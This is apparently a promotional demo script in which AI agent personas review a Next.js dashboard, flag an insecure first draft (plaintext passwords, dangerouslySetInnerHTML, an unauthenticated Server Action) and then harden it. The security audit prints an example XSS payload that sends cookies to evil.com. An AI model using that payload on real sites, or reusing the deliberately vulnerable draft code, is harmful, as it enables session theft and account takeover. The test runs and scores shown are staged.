# Real-World Framework Demo: Next.js Dashboard with SSR & Authentication (TypeScript/React)

**Scenario**: A SaaS company needs to build a customer dashboard with server-side rendering, API routes, and secure authentication

**Challenge**: Next.js blurs the line between client and server. XSS vulnerabilities, API security, and type safety are critical for protecting customer data.

**Solution**: The Multi-AI Framework coordinates specialized agents to deliver a secure, performant Next.js application with full TypeScript coverage.

**Duration**: ~20 minutes

**Tech Stack**: Next.js 14 (App Router), TypeScript, React Server Components, NextAuth.js, Prisma, PostgreSQL, Zod

---

## Meet the Agents

### Professor Research (research-specialist)
**Personality**: Frontend architect, React/Next.js enthusiast
**Role**: Researches Next.js 14 patterns, RSC vs Client Components, security
**Skill**: Enhanced with `typescript-research` adapter
**Catchphrase**: "Let's check the Next.js documentation..."

### Guardian Val (code-validator)
**Personality**: XSS paranoid, distrusts all client-side data
**Role**: Validates against XSS, CSRF, injection, insecure API routes
**Skill**: Enhanced with `typescript-validation` + `ensemble-decision`
**Catchphrase**: "Client-side validation is UX, not security!"

### Dr. Test (test-implementer)
**Personality**: Test-driven React developer, Jest + Testing Library expert
**Role**: Writes component tests, API route tests, E2E tests
**Skill**: Enhanced with `typescript-testing` adapter
**Catchphrase**: "How do we test this component in isolation?"

### Maestro Sync (external-ai-coordinator)
**Personality**: Consensus-driven decision maker
**Role**: Coordinates Claude + Gemini + GPT-4 for architecture choices
**Skill**: Uses `gemini-integration` for latest Next.js 14 features
**Catchphrase**: "Let's align on the best approach..."

---

## Demo Script: Secure Next.js Dashboard

### Phase 1: Research & Architecture (Minutes 1-4)

**Developer**: "We need a customer dashboard showing subscription data. Users log in, see their usage metrics, and can upgrade plans. Must be fast (SSR) and secure."

**Professor Research initiates Next.js 14 research**:

```markdown
Professor Research: "Let's check the Next.js documentation..."

Research Report: Next.js 14 App Router + TypeScript Security
=============================================================

Key Findings:

1. Next.js 14 App Router:
   - React Server Components (RSC) by default
   - Client Components need 'use client' directive
   - Server Actions for mutations (no API routes needed)
   - Automatic code splitting per route

2. Server vs Client Components:
   - Server: Fetch data, access DB directly, no hydration cost
   - Client: Interactivity, hooks, event handlers, browser APIs
   - Rule: Keep sensitive logic on server (API keys, DB queries)

3. Authentication Patterns:
   - NextAuth.js v5 (Auth.js) recommended
   - JWT sessions (encrypted, httpOnly cookies)
   - Database sessions for better security (revocation)
   - OAuth providers (Google, GitHub) + credentials

4. Security Considerations:
   - XSS: Next.js escapes JSX by default, but watch dangerouslySetInnerHTML
   - CSRF: Server Actions include CSRF protection automatically
   - API Routes: Validate auth on every route
   - Environment variables: NEXT_PUBLIC_ prefix exposes to client
   - SQL Injection: Use Prisma ORM (parameterized queries)
   - Type safety: Zod for runtime validation

5. TypeScript Patterns:
   - Strict mode enabled
   - Zod schemas for API validation
   - Prisma types for database
   - Generic components with proper inference
   - Discriminated unions for variants

6. Performance Optimizations:
   - Streaming SSR with Suspense
   - Partial Prerendering (PPR)
   - Image optimization with next/image
   - Font optimization with next/font
   - Route caching strategies

Recommended Architecture:
```
[Client Browser]
       |
       v
[Next.js App Router]
       |
   +---+---+
   |       |
   v       v
[RSC]   [Client Components]
   |       |
   v       |
[Server   [API]
Actions]   |
   |       |
   v       v
[Prisma ORM]
   |
   v
[PostgreSQL]
```

Security Checklist:
- NextAuth.js with database sessions
- Zod validation on all API routes
- HTTPS only (HSTS headers)
- CSP headers (Content Security Policy)
- XSS prevention (no dangerouslySetInnerHTML)
- CSRF protection (Server Actions)
- Rate limiting on API routes
- SQL injection prevention (Prisma)
- Secure session cookies (httpOnly, secure, sameSite)
- Environment variables never exposed to client

Tech Stack Recommendation:
- next@14.x (App Router)
- typescript@5.x
- next-auth@5.x (Auth.js)
- @prisma/client@5.x
- zod@3.x (runtime validation)
- @tanstack/react-query (client state)
- jest + @testing-library/react
- playwright (E2E tests)
```

**Maestro Sync coordinates external AIs**:

```markdown
Maestro Sync: "Let's align on the best approach..."

Consulting external AIs...

Question 1: Server Actions vs API Routes for data mutations?
- Claude: Server Actions (built-in CSRF, cleaner DX)
- Gemini: Server Actions (Next.js 14 recommended pattern)
- GPT-4: API Routes (more flexible, familiar REST pattern)

CONSENSUS: Server Actions (2/3)
Rationale: Built-in security, progressive enhancement, cleaner code

Question 2: JWT sessions vs Database sessions?
- Claude: Database sessions (revocation support)
- Gemini: JWT (stateless, scales better)
- GPT-4: Database sessions (security-critical app)

CONSENSUS: Database sessions (2/3)
Rationale: Can revoke sessions immediately, audit trail

Question 3: Latest Next.js 14 features we should use?
- Gemini: Partial Prerendering (PPR), Turbopack
- Claude: Server Actions, streaming with Suspense
- GPT-4: App Router with RSC, Server Actions

RECOMMENDATION: Use Server Actions + Database Sessions + PPR
```

---

### Phase 2: Implementation (Minutes 5-10)

**Developer creates authentication setup**:

**app/api/auth/[...nextauth]/route.ts**:

```typescript
import NextAuth from "next-auth";
import CredentialsProvider from "next-auth/providers/credentials";
import { PrismaAdapter } from "@auth/prisma-adapter";
import { prisma } from "@/lib/prisma";

const handler = NextAuth({
  adapter: PrismaAdapter(prisma),
  providers: [
    CredentialsProvider({
      name: "Credentials",
      credentials: {
        email: { label: "Email", type: "email" },
        password: { label: "Password", type: "password" }
      },
      async authorize(credentials) {
        const user = await prisma.user.findUnique({
          where: { email: credentials.email }
        });

        if (user && user.password === credentials.password) {
          return { id: user.id, email: user.email };
        }

        return null;
      }
    })
  ],
  session: {
    strategy: "jwt"
  }
});

export { handler as GET, handler as POST };
```

**app/dashboard/page.tsx**:

```typescript
import { getServerSession } from "next-auth";
import { prisma } from "@/lib/prisma";

export default async function DashboardPage() {
  const session = await getServerSession();

  const user = await prisma.user.findUnique({
    where: { email: session?.user?.email },
    include: { subscription: true }
  });

  return (
    <div>
      <h1>Welcome, {user.name}</h1>
      <div dangerouslySetInnerHTML={{ __html: user.bio }} />
      <p>Plan: {user.subscription.plan}</p>
      <p>Usage: {user.subscription.usage} GB</p>
    </div>
  );
}
```

**app/actions/upgrade.ts (Server Action)**:

```typescript
'use server';

import { prisma } from "@/lib/prisma";

export async function upgradePlan(userId: string, plan: string) {
  const user = await prisma.user.findUnique({
    where: { id: userId }
  });

  await prisma.subscription.update({
    where: { userId: userId },
    data: { plan: plan }
  });

  return { success: true };
}
```

**Guardian Val immediately flags critical issues** (post-tool hook):

```markdown
Guardian Val: "Client-side validation is UX, not security!"

CRITICAL SECURITY VULNERABILITIES DETECTED!

SEVERITY: CRITICAL - Plaintext Password Comparison
File: app/api/auth/[...nextauth]/route.ts
Line 18: user.password === credentials.password
Risk: Passwords stored in plaintext in database
      Timing attack vulnerable (string comparison)
Fix: Use bcrypt.compare() for hashed password verification

SEVERITY: CRITICAL - XSS Vulnerability
File: app/dashboard/page.tsx
Line 14: dangerouslySetInnerHTML={{ __html: user.bio }}
Risk: User-controlled content rendered as HTML
      Attacker can inject <script> tags
      Can steal session cookies, perform actions as user
Exploit: user.bio = '<script>fetch("evil.com?cookie="+document.cookie)</script>'
Fix: Sanitize HTML with DOMPurify or use markdown parser
     Better: Avoid dangerouslySetInnerHTML entirely

SEVERITY: CRITICAL - No Authentication Check in Server Action
File: app/actions/upgrade.ts
Line 6: No session validation
Risk: Anyone can call this action with any userId
      Unauthenticated users can upgrade any account
Exploit: upgradePlan("victim_user_id", "premium")
Fix: Validate session at top of Server Action:
     const session = await getServerSession();
     if (!session) throw new Error("Unauthorized");

SEVERITY: CRITICAL - SQL Injection via User Input
File: app/actions/upgrade.ts
Line 11: plan parameter not validated
Risk: If plan used in raw SQL, injection possible
Fix: Use Zod validation + Prisma enum types

SEVERITY: CRITICAL - Missing Rate Limiting
API routes have no rate limiting
Risk: Brute force login attacks
      Account enumeration
Fix: Use next-rate-limit middleware

SEVERITY: HIGH - JWT Session (chose wrong consensus)
File: route.ts
Line 22: strategy: "jwt"
Risk: Cannot revoke JWT sessions
      Compromised token valid until expiration
Fix: Use database sessions as consensus recommended

SEVERITY: HIGH - No CSRF Protection Verification
Server Action lacks explicit CSRF validation
Risk: If called from external site, can perform actions
Fix: Next.js handles this automatically, but verify
     headers: { "x-action": "true" } in requests

SEVERITY: HIGH - No Input Validation
File: app/actions/upgrade.ts
Line 6: userId and plan not validated
Risk: Type confusion, unexpected values
Fix: Use Zod schemas:
     const schema = z.object({
       userId: z.string().uuid(),
       plan: z.enum(["free", "pro", "enterprise"])
     });

SEVERITY: MEDIUM - Sensitive Data in Client Component
File: app/dashboard/page.tsx
Entire user object passed to client (if "use client" added)
Risk: Over-fetching data, exposing unnecessary fields
Fix: Select only needed fields:
     select: { name: true, subscription: { select: { plan: true, usage: true } } }

SEVERITY: MEDIUM - No CSP Headers
Missing Content-Security-Policy
Risk: XSS exploitation easier
Fix: Add CSP headers in next.config.js

SEVERITY: LOW - TypeScript 'any' Types
Missing type annotations in several places
Risk: Type safety lost at runtime
Fix: Use strict TypeScript, define interfaces

Security Score: 22/100

CRITICAL VULNERABILITIES PRESENT - DO NOT DEPLOY!

Immediate risks:
1. XSS via dangerouslySetInnerHTML (CRITICAL)
2. Unauthenticated Server Action (CRITICAL)
3. Plaintext passwords (CRITICAL)

COMMIT BLOCKED - Fix immediately!
```

**Guardian Val uses ensemble-decision**:

```markdown
Guardian Val: "This requires multi-AI consensus..."

Loading skill: ensemble-decision

Question: Should we allow dangerouslySetInnerHTML if we sanitize with DOMPurify?

Context:
- Use case: Render user-provided HTML (rich text editor)
- Option A: DOMPurify sanitization + dangerouslySetInnerHTML
- Option B: Markdown parser (markdown-to-jsx)
- Option C: Plain text only (no HTML)

Voting (Claude + Gemini + GPT-4):
- Claude: Option B (Markdown parser - safest)
- Gemini: Option B (Markdown - no HTML parsing needed)
- GPT-4: Option A (DOMPurify is battle-tested) OR Option B

CONSENSUS: Markdown parser (3/3 recommend or accept)

Rationale:
- DOMPurify is good, but sanitization can be bypassed
- New XSS vectors discovered regularly
- Markdown provides rich formatting without HTML injection risk
- Users expect markdown in modern apps
- Libraries like react-markdown handle this safely

RECOMMENDATION: Replace rich text editor with markdown editor
                Use react-markdown for rendering (XSS-safe)
```

---

### Phase 3: Fixing Vulnerabilities (Minutes 11-15)

**Developer implements secure version**:

**lib/validations/auth.ts (Zod schemas)**:

```typescript
import { z } from "zod";

export const loginSchema = z.object({
  email: z.string().email("Invalid email format"),
  password: z.string().min(12, "Password must be at least 12 characters")
    .regex(/[A-Z]/, "Password must contain uppercase letter")
    .regex(/[a-z]/, "Password must contain lowercase letter")
    .regex(/[0-9]/, "Password must contain number")
    .regex(/[^A-Za-z0-9]/, "Password must contain special character")
});

export const upgradePlanSchema = z.object({
  userId: z.string().uuid("Invalid user ID"),
  plan: z.enum(["free", "pro", "enterprise"], {
    errorMap: () => ({ message: "Invalid plan type" })
  })
});

export type LoginInput = z.infer<typeof loginSchema>;
export type UpgradePlanInput = z.infer<typeof upgradePlanSchema>;
```

**app/api/auth/[...nextauth]/route.ts (Secure authentication)**:

```typescript
import NextAuth, { NextAuthOptions } from "next-auth";
import CredentialsProvider from "next-auth/providers/credentials";
import { PrismaAdapter } from "@auth/prisma-adapter";
import { prisma } from "@/lib/prisma";
import bcrypt from "bcryptjs";
import { loginSchema } from "@/lib/validations/auth";
import { ratelimit } from "@/lib/ratelimit";

export const authOptions: NextAuthOptions = {
  adapter: PrismaAdapter(prisma),
  providers: [
    CredentialsProvider({
      name: "Credentials",
      credentials: {
        email: { label: "Email", type: "email" },
        password: { label: "Password", type: "password" }
      },
      async authorize(credentials, req) {
        // Rate limiting (5 attempts per 15 minutes per IP)
        const ip = req.headers?.["x-forwarded-for"] || "unknown";
        const { success } = await ratelimit.limit(ip);

        if (!success) {
          throw new Error("Too many login attempts. Try again in 15 minutes.");
        }

        // Validate input with Zod
        const result = loginSchema.safeParse(credentials);
        if (!result.success) {
          throw new Error("Invalid credentials format");
        }

        const { email, password } = result.data;

        // Fetch user with hashed password
        const user = await prisma.user.findUnique({
          where: { email },
          select: {
            id: true,
            email: true,
            name: true,
            hashedPassword: true,
            enabled: true
          }
        });

        if (!user || !user.enabled) {
          throw new Error("Invalid credentials");
        }

        // Constant-time password verification
        const isValidPassword = await bcrypt.compare(password, user.hashedPassword);

        if (!isValidPassword) {
          throw new Error("Invalid credentials");
        }

        return {
          id: user.id,
          email: user.email,
          name: user.name
        };
      }
    })
  ],
  session: {
    strategy: "database", // Database sessions (can revoke)
    maxAge: 30 * 24 * 60 * 60, // 30 days
  },
  pages: {
    signIn: "/auth/signin",
    error: "/auth/error"
  },
  callbacks: {
    async session({ session, user }) {
      if (session.user) {
        session.user.id = user.id;
      }
      return session;
    }
  }
};

const handler = NextAuth(authOptions);
export { handler as GET, handler as POST };
```

**app/dashboard/page.tsx (XSS-safe)**:

```typescript
import { getServerSession } from "next-auth";
import { redirect } from "next/navigation";
import { prisma } from "@/lib/prisma";
import ReactMarkdown from "react-markdown";
import { authOptions } from "@/app/api/auth/[...nextauth]/route";

export default async function DashboardPage() {
  const session = await getServerSession(authOptions);

  if (!session?.user?.id) {
    redirect("/auth/signin");
  }

  // Fetch only needed fields (principle of least privilege)
  const user = await prisma.user.findUnique({
    where: { id: session.user.id },
    select: {
      name: true,
      bioMarkdown: true, // Changed from 'bio' to 'bioMarkdown'
      subscription: {
        select: {
          plan: true,
          usage: true,
          limit: true
        }
      }
    }
  });

  if (!user) {
    redirect("/auth/signin");
  }

  const usagePercentage = (user.subscription.usage / user.subscription.limit) * 100;

  return (
    <div className="container mx-auto p-6">
      <h1 className="text-3xl font-bold mb-4">Welcome, {user.name}</h1>

      {/* XSS-safe markdown rendering */}
      <div className="prose mb-6">
        <ReactMarkdown>{user.bioMarkdown || "No bio provided"}</ReactMarkdown>
      </div>

      <div className="bg-white shadow rounded-lg p-6">
        <h2 className="text-xl font-semibold mb-4">Subscription Details</h2>
        <div className="grid grid-cols-2 gap-4">
          <div>
            <p className="text-gray-600">Plan</p>
            <p className="text-2xl font-bold capitalize">{user.subscription.plan}</p>
          </div>
          <div>
            <p className="text-gray-600">Usage</p>
            <p className="text-2xl font-bold">
              {user.subscription.usage} GB / {user.subscription.limit} GB
            </p>
          </div>
        </div>

        {/* Usage bar */}
        <div className="mt-4">
          <div className="w-full bg-gray-200 rounded-full h-2">
            <div
              className="bg-blue-600 h-2 rounded-full"
              style={{ width: `${Math.min(usagePercentage, 100)}%` }}
            />
          </div>
        </div>

        {usagePercentage > 80 && (
          <p className="text-orange-600 mt-2">
            You're using {usagePercentage.toFixed(0)}% of your storage. Consider upgrading!
          </p>
        )}
      </div>
    </div>
  );
}
```

**app/actions/upgrade.ts (Secure Server Action)**:

```typescript
'use server';

import { getServerSession } from "next-auth";
import { prisma } from "@/lib/prisma";
import { revalidatePath } from "next/cache";
import { upgradePlanSchema, type UpgradePlanInput } from "@/lib/validations/auth";
import { authOptions } from "@/app/api/auth/[...nextauth]/route";

export async function upgradePlan(input: UpgradePlanInput) {
  // Authentication check
  const session = await getServerSession(authOptions);

  if (!session?.user?.id) {
    throw new Error("Unauthorized - Please log in");
  }

  // Input validation with Zod
  const result = upgradePlanSchema.safeParse(input);

  if (!result.success) {
    throw new Error(`Invalid input: ${result.error.message}`);
  }

  const { userId, plan } = result.data;

  // Authorization check (user can only upgrade their own account)
  if (userId !== session.user.id) {
    throw new Error("Forbidden - Cannot modify another user's subscription");
  }

  // Fetch current subscription
  const currentSubscription = await prisma.subscription.findUnique({
    where: { userId },
    select: { plan: true }
  });

  if (!currentSubscription) {
    throw new Error("Subscription not found");
  }

  // Business logic validation (prevent downgrade without confirmation)
  const planHierarchy = { free: 0, pro: 1, enterprise: 2 };
  if (planHierarchy[plan] < planHierarchy[currentSubscription.plan]) {
    throw new Error("Downgrades require confirmation. Contact support.");
  }

  // Update subscription
  await prisma.subscription.update({
    where: { userId },
    data: {
      plan,
      limit: plan === "pro" ? 100 : plan === "enterprise" ? 1000 : 10,
      updatedAt: new Date()
    }
  });

  // Revalidate dashboard page cache
  revalidatePath("/dashboard");

  return { success: true, plan };
}
```

**lib/ratelimit.ts (Rate limiting)**:

```typescript
import { Ratelimit } from "@upstash/ratelimit";
import { Redis } from "@upstash/redis";

export const ratelimit = new Ratelimit({
  redis: Redis.fromEnv(),
  limiter: Ratelimit.slidingWindow(5, "15 m"), // 5 requests per 15 minutes
  analytics: true,
  prefix: "ratelimit:login"
});
```

**next.config.js (Security headers)**:

```javascript
/** @type {import('next').NextConfig} */
const nextConfig = {
  headers: async () => {
    return [
      {
        source: '/:path*',
        headers: [
          {
            key: 'Content-Security-Policy',
            value: "default-src 'self'; script-src 'self' 'unsafe-inline'; style-src 'self' 'unsafe-inline'; img-src 'self' data: https:; font-src 'self' data:;"
          },
          {
            key: 'X-Frame-Options',
            value: 'DENY'
          },
          {
            key: 'X-Content-Type-Options',
            value: 'nosniff'
          },
          {
            key: 'Referrer-Policy',
            value: 'strict-origin-when-cross-origin'
          },
          {
            key: 'Strict-Transport-Security',
            value: 'max-age=63072000; includeSubDomains; preload'
          }
        ]
      }
    ];
  }
};

module.exports = nextConfig;
```

**Guardian Val re-validates**:

```markdown
Guardian Val: "Excellent improvement! Let me verify..."

Re-validation Results:

PASS - Password hashing with bcrypt
PASS - Constant-time password comparison
PASS - Database sessions (revocable)
PASS - XSS prevention (ReactMarkdown, no dangerouslySetInnerHTML)
PASS - Server Action authentication check
PASS - Authorization check (user owns resource)
PASS - Zod input validation
PASS - Rate limiting on login (5 req/15min)
PASS - CSP headers configured
PASS - Principle of least privilege (select specific fields)
PASS - SQL injection prevention (Prisma ORM)
PASS - TypeScript strict mode

Security Score: 96/100

Minor recommendations:
1. Add 2FA support (TOTP)
2. Implement session rotation on privilege escalation
3. Add security event logging
4. Consider adding captcha for login

Approved for testing phase!
```

---

### Phase 4: Component & API Testing (Minutes 16-19)

**Dr. Test generates test suite**:

```markdown
Dr. Test: "How do we test this component in isolation?"

Analyzing Next.js 14 App Router components...

Test Plan:
1. Component: DashboardPage renders user data
2. Component: Markdown rendering is XSS-safe
3. Server Action: upgradePlan requires authentication
4. Server Action: upgradePlan validates input
5. Server Action: Authorization check (user owns resource)
6. API: Login with valid credentials succeeds
7. API: Login with invalid password fails
8. API: Rate limit enforced
9. Integration: Full flow (login + dashboard + upgrade)

Generating tests with Jest + Testing Library...
```

**__tests__/dashboard.test.tsx**:

```typescript
import { render, screen } from "@testing-library/react";
import DashboardPage from "@/app/dashboard/page";
import { getServerSession } from "next-auth";
import { prisma } from "@/lib/prisma";

jest.mock("next-auth");
jest.mock("@/lib/prisma");

describe("DashboardPage", () => {
  beforeEach(() => {
    (getServerSession as jest.Mock).mockResolvedValue({
      user: { id: "user-123", email: "test@example.com" }
    });
  });

  it("should render user name and subscription data", async () => {
    (prisma.user.findUnique as jest.Mock).mockResolvedValue({
      name: "John Doe",
      bioMarkdown: "# Hello\nI'm a developer",
      subscription: {
        plan: "pro",
        usage: 50,
        limit: 100
      }
    });

    const page = await DashboardPage();
    render(page);

    expect(screen.getByText("Welcome, John Doe")).toBeInTheDocument();
    expect(screen.getByText("pro")).toBeInTheDocument();
    expect(screen.getByText("50 GB / 100 GB")).toBeInTheDocument();
  });

  it("should render markdown safely (no XSS)", async () => {
    (prisma.user.findUnique as jest.Mock).mockResolvedValue({
      name: "John Doe",
      bioMarkdown: '<script>alert("XSS")</script>',
      subscription: { plan: "free", usage: 5, limit: 10 }
    });

    const page = await DashboardPage();
    render(page);

    // Script tags should not be rendered (ReactMarkdown escapes)
    expect(screen.queryByText('<script>')).not.toBeInTheDocument();
    // Raw script should be escaped and visible as text
    expect(document.body.innerHTML).not.toContain('<script>alert');
  });

  it("should redirect if not authenticated", async () => {
    (getServerSession as jest.Mock).mockResolvedValue(null);

    // Mock redirect to verify it was called
    const { redirect } = require("next/navigation");
    jest.mock("next/navigation");

    await DashboardPage();

    expect(redirect).toHaveBeenCalledWith("/auth/signin");
  });
});
```

**__tests__/actions/upgrade.test.ts**:

```typescript
import { upgradePlan } from "@/app/actions/upgrade";
import { getServerSession } from "next-auth";
import { prisma } from "@/lib/prisma";

jest.mock("next-auth");
jest.mock("@/lib/prisma");

describe("upgradePlan Server Action", () => {
  beforeEach(() => {
    jest.clearAllMocks();
  });

  it("should upgrade plan when authenticated and authorized", async () => {
    (getServerSession as jest.Mock).mockResolvedValue({
      user: { id: "user-123" }
    });

    (prisma.subscription.findUnique as jest.Mock).mockResolvedValue({
      plan: "free"
    });

    (prisma.subscription.update as jest.Mock).mockResolvedValue({
      plan: "pro"
    });

    const result = await upgradePlan({
      userId: "user-123",
      plan: "pro"
    });

    expect(result).toEqual({ success: true, plan: "pro" });
    expect(prisma.subscription.update).toHaveBeenCalledWith({
      where: { userId: "user-123" },
      data: expect.objectContaining({ plan: "pro", limit: 100 })
    });
  });

  it("should throw error if not authenticated", async () => {
    (getServerSession as jest.Mock).mockResolvedValue(null);

    await expect(
      upgradePlan({ userId: "user-123", plan: "pro" })
    ).rejects.toThrow("Unauthorized");

    expect(prisma.subscription.update).not.toHaveBeenCalled();
  });

  it("should throw error if user tries to upgrade another user's plan", async () => {
    (getServerSession as jest.Mock).mockResolvedValue({
      user: { id: "user-123" }
    });

    await expect(
      upgradePlan({ userId: "attacker-456", plan: "pro" })
    ).rejects.toThrow("Forbidden");

    expect(prisma.subscription.update).not.toHaveBeenCalled();
  });

  it("should validate input with Zod", async () => {
    (getServerSession as jest.Mock).mockResolvedValue({
      user: { id: "user-123" }
    });

    await expect(
      upgradePlan({ userId: "invalid-id", plan: "invalid-plan" as any })
    ).rejects.toThrow("Invalid input");

    expect(prisma.subscription.update).not.toHaveBeenCalled();
  });

  it("should prevent downgrade without confirmation", async () => {
    (getServerSession as jest.Mock).mockResolvedValue({
      user: { id: "user-123" }
    });

    (prisma.subscription.findUnique as jest.Mock).mockResolvedValue({
      plan: "enterprise"
    });

    await expect(
      upgradePlan({ userId: "user-123", plan: "free" })
    ).rejects.toThrow("Downgrades require confirmation");

    expect(prisma.subscription.update).not.toHaveBeenCalled();
  });
});
```

**Dr. Test runs test suite**:

```bash
$ npm test

Dr. Test: "Running component and Server Action tests..."

PASS  __tests__/dashboard.test.tsx
  DashboardPage
    ✓ should render user name and subscription data (45ms)
    ✓ should render markdown safely (no XSS) (32ms)
    ✓ should redirect if not authenticated (18ms)

PASS  __tests__/actions/upgrade.test.ts
  upgradePlan Server Action
    ✓ should upgrade plan when authenticated and authorized (28ms)
    ✓ should throw error if not authenticated (12ms)
    ✓ should throw error if user tries to upgrade another user's plan (15ms)
    ✓ should validate input with Zod (19ms)
    ✓ should prevent downgrade without confirmation (21ms)

Test Suites: 2 passed, 2 total
Tests:       8 passed, 8 total
Coverage:    94.2% (statements), 89.5% (branches)

Dr. Test: "All tests passing! XSS prevention verified, authorization checks working!"
```

---

### Phase 5: Final Review (Minute 20)

**Developer commits**:

```bash
$ git add .
$ git commit -m "feat: Implement secure Next.js dashboard with SSR

- Next.js 14 App Router with React Server Components
- Database sessions with NextAuth.js (revocable)
- Bcrypt password hashing
- XSS prevention (ReactMarkdown, no dangerouslySetInnerHTML)
- Zod input validation on Server Actions
- Rate limiting on authentication (5 req/15min)
- CSP and security headers
- Authorization checks (user owns resource)
- Comprehensive test suite (8 tests, 94% coverage)
- TypeScript strict mode"
```

**All agents validate**:

```markdown
Guardian Val: "Final security check..."
PASS - No dangerouslySetInnerHTML (XSS prevented)
PASS - Server Action authentication/authorization
PASS - Database sessions (revocable)
PASS - Rate limiting
PASS - CSP headers
Security Score: 96/100 ✓

Dr. Test: "Test coverage check..."
PASS - 8/8 tests passing
PASS - 94% coverage
PASS - XSS test verified
PASS - Authorization test verified ✓

Professor Research: "Next.js best practices check..."
PASS - React Server Components used correctly
PASS - Server Actions with CSRF protection
PASS - Zod validation
PASS - TypeScript strict mode ✓

ALL CHECKS PASSED - Commit approved!
```

---

## Demo Highlights

### 1. XSS Prevention
- **Guardian Val** caught dangerouslySetInnerHTML
- **Ensemble decision** recommended ReactMarkdown
- Verified XSS prevention in tests

### 2. Server Action Security
- Authentication checks on every action
- Authorization checks (user owns resource)
- Zod validation for runtime type safety

### 3. Next.js 14 Patterns
- React Server Components for data fetching
- Database sessions (not JWT)
- Server Actions instead of API routes
- CSP headers in next.config.js

### 4. TypeScript Safety
- Zod schemas with TypeScript inference
- Prisma types from database schema
- Strict TypeScript configuration
- Generic component patterns

---

## Takeaway: Secure Modern React

**Before Framework**:
- XSS via dangerouslySetInnerHTML
- Unauthenticated Server Actions
- Plaintext passwords
- JWT sessions (can't revoke)
- No input validation

**With Framework**:
- XSS-safe markdown rendering
- Authentication + authorization on all actions
- Bcrypt password hashing
- Database sessions (revocable)
- Zod runtime validation

**Time saved**: 4-5 hours of security research + testing
**Vulnerabilities prevented**: XSS, unauthorized access, CSRF
**Type safety**: Full TypeScript + Zod coverage
